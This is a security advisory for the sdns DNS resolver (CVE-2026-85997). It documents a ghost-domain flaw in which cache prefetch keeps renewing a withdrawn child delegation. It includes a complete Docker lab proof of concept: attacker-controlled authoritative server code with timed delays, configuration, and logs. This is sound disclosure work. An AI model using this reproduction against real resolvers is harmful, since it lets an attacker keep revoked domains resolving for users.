---
id: "ghsa-mqfw-f48p-2vc8"
title: "GHSA-mqfw-f48p-2vc8: sdns: Ghost-domain attack with prefetch after parent delegation withdrawal"
aliases:
  - "GHSA-mqfw-f48p-2vc8"
  - "CVE-2026-85997"
order: 79738788
ghsa:
  id: "GHSA-mqfw-f48p-2vc8"
  severity: "HIGH"
  published: "2026-12-11T17:54:42Z"
  modified: "2026-12-11T17:54:43Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/semihalev/sdns"
  cwes:
    - "CWE-672"
---

# GHSA-mqfw-f48p-2vc8: sdns: Ghost-domain attack with prefetch after parent delegation withdrawal

| Field | Value |
| --- | --- |
| Advisory | GHSA-mqfw-f48p-2vc8 |
| Aliases | CVE-2026-85997 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:H/AT:P/PR:N/UI:N/VC:N/VI:H/VA:N/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-672](https://cwe.mitre.org/data/definitions/672.html) |
| Published | 2026-12-11T17:54:42Z |
| Modified | 2026-12-11T17:54:43Z |
| Reviewed by GitHub | 2026-12-11T17:54:42Z |
| Published by NVD | 2026-12-10T19:22:01Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/semihalev/sdns | introduced 0, fixed 1.7.3 |  |

## Details

#### Summary

There appears to be a ghost-domain behavior in SDNS when cache prefetch is enabled.

In a local Docker lab, after the parent zone had already withdrawn the delegation for `loop.ghostzone.` and was returning `NXDOMAIN` for descendants, SDNS still refreshed the former child-side `NS` RRset from the old child authoritative server and continued returning positive answers below the withdrawn child.

The key observation is that the refresh/prefetch path did not go back to the parent authority to confirm that `loop.ghostzone.` was still delegated. Instead, SDNS reused the cached nameserver information for `loop.ghostzone.` and sent the refresh query to the former child server.

Generative AI tools were used for lab automation and report drafting, but the behavior was manually verified in a Docker lab before writing this issue.

#### Tested version

```text
sdns v1.7.2
go version: go1.26.5
platform: linux/arm64
```

The GitHub release/tag checked during the test was:

```text
tag: v1.7.2
commit: 5c33725d7cf8d01a30465fd0db63bf1dbba5f326
release: https://github.com/semihalev/sdns/releases/tag/v1.7.2
```

#### Preconditions and assumptions

This report is based on a controlled resolver lab, not an Internet-wide claim about all deployments.

The confirmed reproduction used these conditions:

- SDNS is acting as a recursive resolver with caching enabled.
- `prefetch` is enabled.
- DNSSEC validation is disabled for the synthetic test namespace.
- QNAME minimization is disabled in the lab (`qname_min_level = 0`).
- The former child authoritative server remains reachable after the parent withdraws the delegation.
- The former child can delay `NS` responses so that refresh timing crosses the prior lease boundary.
- The lab uses synthetic root, parent, and child authorities inside one Docker network.

The attacker model in this lab is not spoofing-only. The attacker controls the former child authoritative server and can cause/observe recursive queries. The parent withdrawal behavior is simulated by the lab parent authority.

#### Impact

The impact is namespace inconsistency after delegation withdrawal:

- The parent zone has withdrawn the child delegation.
- The parent returns `NXDOMAIN` for names below the removed child.
- SDNS continues to return positive answers below the removed child.
- SDNS refreshes the old `loop.ghostzone. NS` RRset from the former child authority.

In the verified run:

```json
{
  "sdns_version": "sdns v1.7.2\ngo version: go1.26.5\nplatform: linux/arm64",
  "prefetch_percent": 25,
  "prefetch_metric_delta": 2.0,
  "withdraw_after": 5.0,
  "child_ns_ttl": 12,
  "child_a_ttl": 12,
  "refreshes": 2,
  "ghost_events": 1,
  "ghost_seen": true,
  "parent_nxdomain_seen": true,
  "first_ghost_at": 24.673,
  "success": true
}
```

This is not a resource-exhaustion report. The issue is stale continued resolution below a no-longer-delegated child zone.

#### Lab topology

The Docker lab has four containers on a private bridge network:

```text
root     synthetic root authority              10.58.0.10:53
parent   authority for ghostzone.              10.58.0.11:53
child    former child authority                10.58.0.12:53
repro    SDNS recursive resolver + test script 10.58.0.13:53
```

Authoritative behavior:

- The root delegates `ghostzone.` to `ns.ghostzone.` at `10.58.0.11`.
- Before withdrawal, the parent delegates `loop.ghostzone.` to `ns.loop.ghostzone.` at `10.58.0.12` with TTL `4`.
- After `WITHDRAW_AFTER=5.0` seconds, the parent returns `NXDOMAIN` for descendants below `loop.ghostzone.`.
- The child continues to answer:
  - `loop.ghostzone. NS` with TTL `12`
  - `ns.loop.ghostzone. A` as `10.58.0.12`
  - `www.loop.ghostzone. A` as `192.0.2.55` with TTL `12`
- The child deliberately delays some `loop.ghostzone. NS` responses to make the prefetch/refresh race deterministic.

#### SDNS configuration used

The exact SDNS config generated by the harness was:

```toml
version = "1.7.0"
directory = "/artifacts/sdns-run"
bind = "10.58.0.13:53"
api = "127.0.0.1:9188"
outboundips = ["10.58.0.13"]
rootservers = ["10.58.0.10:53"]
root6servers = []
dnssec = "off"
forwarderservers = []
loglevel = "debug"
querytimeout = "10s"
timeout = "2s"
expire = 600
cachesize = 100000
prefetch = 25
qname_min_level = 0
chaos = true
tcpkeepalive = false
reflexenabled = true
reflexblockmode = false
reflexlearningmode = true
reflexthreshold = 1.0
```

Note: `version = "1.7.0"` is the configuration format field. The tested SDNS binary is `sdns v1.7.2`.

#### Docker environment

I reproduced this on Docker Desktop using Linux arm64 containers.

Base images:

```text
golang:1.26-bookworm
debian:bookworm-slim
python:3.12-slim
```

The SDNS image was built from the `v1.7.2` source tarball:

```bash
curl -L \
  -o sdns-v1.7.2.tar.gz \
  https://api.github.com/repos/semihalev/sdns/tarball/refs/tags/v1.7.2
```

The relevant `Dockerfile.sdns` build logic was:

```dockerfile
FROM golang:1.26-bookworm AS build

WORKDIR /src
ADD sdns-v1.7.2.tar.gz /src/

RUN set -eux; \
    srcdir="$(find /src -mindepth 1 -maxdepth 1 -type d | head -n 1)"; \
    cd "$srcdir"; \
    CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o /usr/local/bin/sdns .

FROM debian:bookworm-slim

ENV DEBIAN_FRONTEND=noninteractive \
    PYTHONDONTWRITEBYTECODE=1 \
    PYTHONUNBUFFERED=1

RUN set -eux; \
    apt-get update; \
    apt-get install -y --no-install-recommends ca-certificates dnsutils python3; \
    rm -rf /var/lib/apt/lists/*

COPY --from=build /usr/local/bin/sdns /usr/local/bin/sdns

WORKDIR /lab
COPY reproduce_sdns_ghost.py /lab/reproduce_sdns_ghost.py

ENTRYPOINT ["python3", "/lab/reproduce_sdns_ghost.py"]
```

The authoritative containers used Python and dnspython:

```dockerfile
FROM python:3.12-slim

ENV PYTHONDONTWRITEBYTECODE=1 \
    PYTHONUNBUFFERED=1

WORKDIR /lab

RUN pip install --no-cache-dir dnspython==2.6.1

COPY auth_service.py /lab/auth_service.py

ENTRYPOINT ["python3", "/lab/auth_service.py"]
```

The Docker Compose environment was:

```yaml
name: docker-sdns-latest-ghost

services:
  root:
    build:
      context: .
      dockerfile: Dockerfile.auth
    environment:
      AUTH_ROLE: root
      BIND_IP: 10.58.0.10
      ROOT_IP: 10.58.0.10
      PARENT_IP: 10.58.0.11
      CHILD_IP: 10.58.0.12
      PARENT_ZONE: ghostzone.
      CHILD_LABEL: loop
      WWW_LABEL: www
      AUTH_PORT: 53
    networks:
      ghostnet:
        ipv4_address: 10.58.0.10

  parent:
    build:
      context: .
      dockerfile: Dockerfile.auth
    environment:
      AUTH_ROLE: parent
      BIND_IP: 10.58.0.11
      ROOT_IP: 10.58.0.10
      PARENT_IP: 10.58.0.11
      CHILD_IP: 10.58.0.12
      PARENT_ZONE: ghostzone.
      CHILD_LABEL: loop
      WWW_LABEL: www
      AUTH_PORT: 53
      WITHDRAW_AFTER: 5.0
      PARENT_DELEGATION_TTL: 4
    networks:
      ghostnet:
        ipv4_address: 10.58.0.11

  child:
    build:
      context: .
      dockerfile: Dockerfile.auth
    environment:
      AUTH_ROLE: child
      BIND_IP: 10.58.0.12
      ROOT_IP: 10.58.0.10
      PARENT_IP: 10.58.0.11
      CHILD_IP: 10.58.0.12
      PARENT_ZONE: ghostzone.
      CHILD_LABEL: loop
      WWW_LABEL: www
      AUTH_PORT: 53
      CHILD_NS_TTL: 12
      CHILD_A_TTL: 12
      SEED_DELAY: 4.5
      RENEW_EPSILON: 0.25
      RENEW_WINDOW: 4.5
    networks:
      ghostnet:
        ipv4_address: 10.58.0.12

  repro:
    build:
      context: .
      dockerfile: Dockerfile.sdns
    depends_on:
      root:
        condition: service_started
      parent:
        condition: service_started
      child:
        condition: service_started
    environment:
      ARTIFACT_DIR: /artifacts
      RECURSOR_IP: 10.58.0.13
      ROOT_IP: 10.58.0.10
      PARENT_IP: 10.58.0.11
      CHILD_IP: 10.58.0.12
      PARENT_ZONE: ghostzone.
      CHILD_LABEL: loop
      WWW_LABEL: www
      RECURSOR_PORT: 53
      AUTH_PORT: 53
      API_ADDR: 127.0.0.1:9188
      TRIGGER_TTL: 3
      PREFETCH_PERCENT: 25
      WITHDRAW_AFTER: 5.0
      CHILD_NS_TTL: 12
      CHILD_A_TTL: 12
      SEED_DELAY: 4.5
      RENEW_EPSILON: 0.25
      RENEW_WINDOW: 4.5
      REFRESH_GOAL: 1
      GHOST_GOAL: 1
      OBSERVE_SECONDS: 90
    volumes:
      - ./artifacts:/artifacts
    networks:
      ghostnet:
        ipv4_address: 10.58.0.13

networks:
  ghostnet:
    driver: bridge
    ipam:
      config:
        - subnet: 10.58.0.0/24
```

#### PoC behavior

The authoritative server implements the following behavior:

```python
# parent authority behavior
if qname.is_subdomain(LOOP_APEX):
    arm_clock(f"parent received first loop-apex query for {qname}")
    if now() < WITHDRAW_AFTER:
        # Before withdrawal: delegate loop.ghostzone. to the child.
        add_authority(response, LOOP_APEX_TEXT, PARENT_DELEGATION_TTL, "NS", LOOP_NS_TEXT)
        add_additional(response, LOOP_NS_TEXT, PARENT_DELEGATION_TTL, "A", CHILD_IP)
        return response

    # After withdrawal: parent returns NXDOMAIN for descendants.
    return nxdomain_with_soa(query, TEST_APEX_TEXT, TEST_NS_TEXT, PARENT_HOSTMASTER)
```

```python
# child authority behavior
if qname == LOOP_APEX and qtype == dns.rdatatype.NS:
    delay = maybe_delay_loop_ns()
    if delay > 0:
        time.sleep(delay)

    response = dns.message.make_response(query)
    response.flags |= dns.flags.AA
    add_answer(response, LOOP_APEX_TEXT, CHILD_NS_TTL, "NS", LOOP_NS_TEXT)
    add_additional(response, LOOP_NS_TEXT, CHILD_NS_TTL, "A", CHILD_IP)
    return response

if qname == WWW_LOOP and qtype == dns.rdatatype.A:
    response = dns.message.make_response(query)
    response.flags |= dns.flags.AA
    add_answer(response, WWW_LOOP_TEXT, CHILD_A_TTL, "A", "192.0.2.55")
    return response
```

The reproduction script performs these actions:

1. Starts SDNS with the config shown above.
2. Seeds `loop.ghostzone. NS` through SDNS.
3. Waits until the parent withdrawal has occurred.
4. Repeatedly queries:
   - SDNS for `loop.ghostzone. NS`
   - SDNS for `www.loop.ghostzone. A`
   - the parent authority directly for `www.loop.ghostzone. A`
5. Records a ghost event when:
   - SDNS has refreshed the `loop.ghostzone. NS` TTL upward again,
   - the parent returns `NXDOMAIN`,
   - SDNS still returns `NOERROR` for the descendant `A` record,
   - the event occurs after the original seed lease should have expired.

The run command was:

```bash
REFRESH_GOAL=1 \
GHOST_GOAL=1 \
OBSERVE_SECONDS=90 \
docker compose up --build --abort-on-container-exit --exit-code-from repro
```

#### Current behavior

The run succeeded with:

```text
[result] SUCCESS: reproduced ghost domain on SDNS
```

A compressed timeline from the Docker logs:

```text
parent-1  | [parent   0.000] udp <- 10.58.0.13:48404 q=loop.ghostzone./NS
parent-1  | [parent   0.000] timer armed: parent received first loop-apex query for loop.ghostzone.
child-1   | [child    0.000] udp <- 10.58.0.13:39788 q=loop.ghostzone./NS
child-1   | [child    0.000] timer armed: child received first loop-apex query for loop.ghostzone.
child-1   | [child    4.506] udp <- 10.58.0.13:43303 q=loop.ghostzone./NS
repro-1   | [seed] status=NOERROR ttl=12
```

After the parent withdrawal timer:

```text
parent-1  | [parent   5.087] udp <- 10.58.0.13:43152 q=www.loop.ghostzone./A
repro-1   | [obs 001.0s] ns=NOERROR/10 parent=NXDOMAIN recurA=NOERROR/11
```

Then, when SDNS refreshes the `loop.ghostzone. NS` RRset, the refresh goes to the child:

```text
child-1   | [child   12.347] udp <- 10.58.0.13:36007 q=loop.ghostzone./NS
child-1   | [child   16.351] tcp <- 10.58.0.13:40449 q=loop.ghostzone./NS
repro-1   | [refresh 1] ttl jump to 12 at 12.2s
repro-1   | [obs 012.2s] ns=NOERROR/12 parent=NXDOMAIN recurA=NOERROR/0
child-1   | [child   16.758] udp <- 10.58.0.13:53065 q=loop.ghostzone./NS
child-1   | [child   16.758] udp <- 10.58.0.13:35150 q=www.loop.ghostzone./A
repro-1   | [obs 012.9s] ns=NOERROR/11 parent=NXDOMAIN recurA=NOERROR/11
```

A later cycle produced the recorded ghost event:

```text
child-1   | [child   24.784] udp <- 10.58.0.13:57265 q=loop.ghostzone./NS
child-1   | [child   28.789] tcp <- 10.58.0.13:37471 q=loop.ghostzone./NS
child-1   | [child   28.806] tcp <- 10.58.0.13:51059 q=www.loop.ghostzone./A
parent-1  | [parent  28.824] udp <- 10.58.0.13:34394 q=www.loop.ghostzone./A
repro-1   | [refresh 2] ttl jump to 12 at 24.7s
repro-1   | [ghost 1] parent=NXDOMAIN while recursive A=NOERROR at 24.7s after refresh 2
repro-1   | [obs 024.7s] ns=NOERROR/12 parent=NXDOMAIN recurA=NOERROR/12
```

The SDNS debug log shows the prefetch path using the cached `loop.ghostzone.` nameserver information and sending upstream traffic to the former child `10.58.0.12:53`:

```text
DEBUG Processing prefetch                     query="loop.ghostzone. NS IN"
DEBUG Nameserver cache hit                    query="loop.ghostzone. IN NS" cd=true
DEBUG Query inserted                          zone=loop.ghostzone. query="loop.ghostzone. IN NS"
DEBUG Exchange failed for upstream server     query="loop.ghostzone. IN NS" upstream=10.58.0.12:53 net=udp
DEBUG Query inserted                          zone=loop.ghostzone. query="loop.ghostzone. IN NS"
DEBUG Exchange failed for upstream server     query="loop.ghostzone. IN NS" upstream=10.58.0.12:53 net=udp
DEBUG Prefetch stored in cache                query="loop.ghostzone. NS IN" answers=1 minTTL=12
```

The UDP "failed" lines above are expected in this PoC because the child intentionally delays selected responses; SDNS retries and eventually stores the child response in cache.

The important point is the selected upstream: `10.58.0.12:53`, the former child authority. The parent authority is `10.58.0.11:53`.

#### Direct parent-vs-recursive proof

At the end of the run, the parent authority directly returned `NXDOMAIN`:

```text
; <<>> DiG 9.18.49-1~deb12u1-Debian <<>> @10.58.0.11 -p 53 www.loop.ghostzone. A +norecurse +time=2 +tries=1
;; ->>HEADER<<- opcode: QUERY, status: NXDOMAIN, id: 6155
;; flags: qr aa; QUERY: 1, ANSWER: 0, AUTHORITY: 1, ADDITIONAL: 1

;; QUESTION SECTION:
;www.loop.ghostzone.        IN  A

;; AUTHORITY SECTION:
ghostzone.        30  IN  SOA ns.ghostzone. hostmaster.ghostzone. 1 30 30 30 30
```

But SDNS still returned a positive descendant answer:

```text
; <<>> DiG 9.18.49-1~deb12u1-Debian <<>> @10.58.0.13 -p 53 www.loop.ghostzone. A +time=2 +tries=1
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 38388
;; flags: qr rd ra; QUERY: 1, ANSWER: 1, AUTHORITY: 0, ADDITIONAL: 1

;; QUESTION SECTION:
;www.loop.ghostzone.        IN  A

;; ANSWER SECTION:
www.loop.ghostzone.  12  IN  A  192.0.2.55
```

SDNS also still returned a refreshed child-side `NS` RRset:

```text
; <<>> DiG 9.18.49-1~deb12u1-Debian <<>> @10.58.0.13 -p 53 loop.ghostzone. NS +time=2 +tries=1
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 62458
;; flags: qr rd ra; QUERY: 1, ANSWER: 1, AUTHORITY: 0, ADDITIONAL: 1

;; QUESTION SECTION:
;loop.ghostzone.            IN  NS

;; ANSWER SECTION:
loop.ghostzone.      12  IN  NS ns.loop.ghostzone.
```

#### Expected behavior

When refreshing a cached delegation, SDNS should not allow a removed child delegation to be renewed solely from the former child authority.

At minimum, once the parent has withdrawn the delegation and returns `NXDOMAIN` for descendants, SDNS should not continue returning positive answers below that removed child due to prefetch refresh from the former child.

A safer refresh behavior would be to revalidate the delegation through the parent side before storing or extending the child-side `NS` RRset.

#### Why the refresh goes to the child, not the parent

The parent receives the initial `loop.ghostzone./NS` query before withdrawal:

```text
parent-1 | [parent 0.000] udp <- 10.58.0.13:48404 q=loop.ghostzone./NS
```

After withdrawal, the parent log shows only the harness's direct parent checks for `www.loop.ghostzone./A`, all producing `NXDOMAIN` in the observation output.

The later `loop.ghostzone./NS` refresh traffic appears on the child:

```text
child-1 | [child 12.347] udp <- 10.58.0.13:36007 q=loop.ghostzone./NS
child-1 | [child 16.351] tcp <- 10.58.0.13:40449 q=loop.ghostzone./NS
child-1 | [child 24.784] udp <- 10.58.0.13:57265 q=loop.ghostzone./NS
child-1 | [child 28.789] tcp <- 10.58.0.13:37471 q=loop.ghostzone./NS
```

SDNS's own debug log agrees:

```text
Processing prefetch query="loop.ghostzone. NS IN"
Nameserver cache hit query="loop.ghostzone. IN NS"
Exchange failed for upstream server query="loop.ghostzone. IN NS" upstream=10.58.0.12:53
Prefetch stored in cache query="loop.ghostzone. NS IN" answers=1 minTTL=12
```

So the reproduced behavior is specifically: after the parent-side delegation is no longer valid, SDNS continues to refresh from the former child.

## References

- WEB: <https://github.com/semihalev/sdns/security/advisories/GHSA-mqfw-f48p-2vc8>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-85997>
- WEB: <https://github.com/semihalev/sdns/pull/513>
- WEB: <https://github.com/semihalev/sdns/pull/514>
- WEB: <https://github.com/semihalev/sdns/pull/515>
- WEB: <https://github.com/semihalev/sdns/commit/39825c74fbbc978d626fff340c949d1dcd7c7e16>
- WEB: <https://github.com/semihalev/sdns/commit/a799a5972c5f3a6696554192e1664846b16d9bc9>
- WEB: <https://github.com/semihalev/sdns/commit/f0e26da59a8f65d25170706792016b9c771a1a51>
- PACKAGE: <https://github.com/semihalev/sdns>
- WEB: <https://github.com/semihalev/sdns/releases/tag/v1.7.3>
